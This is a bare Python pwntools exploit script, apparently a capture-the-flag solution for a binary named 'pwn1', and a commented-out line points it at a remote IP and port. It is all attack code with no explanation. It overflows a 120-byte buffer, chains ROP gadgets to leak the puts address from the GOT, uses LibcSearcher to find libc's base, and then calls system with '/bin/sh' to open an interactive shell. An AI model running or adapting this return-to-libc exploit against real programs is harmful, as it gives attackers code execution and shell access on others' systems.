from pwn import*
from LibcSearcher import*

p=process('./pwn1')
#p=remote('124.223.158.81',28176)
elf=ELF("./pwn1")

ret=0x000000000040053e
pop_ret=0x0000000000400793
puts_plt=elf.plt["puts"]
puts_got=elf.got["puts"]
main_addr=elf.symbols["main"]

payload=b'a'*120+p64(pop_ret)+p64(puts_got)+p64(puts_plt)+p64(main_addr)

p.sendline(payload)
puts=u64(p.recvuntil("\x7f")[-6:].ljust(8,b'\x00'))

libc=LibcSearcher('puts',puts)
libcbase=puts-libc.dump('puts')
bin_sh = libcbase + libc.dump('str_bin_sh')
system_addr = libcbase + libc.dump('system')


payload=b'a'*120+p64(pop_ret)+p64(bin_sh)+p64(ret)+p64(system_addr)
p.sendline(payload)
p.interactive()





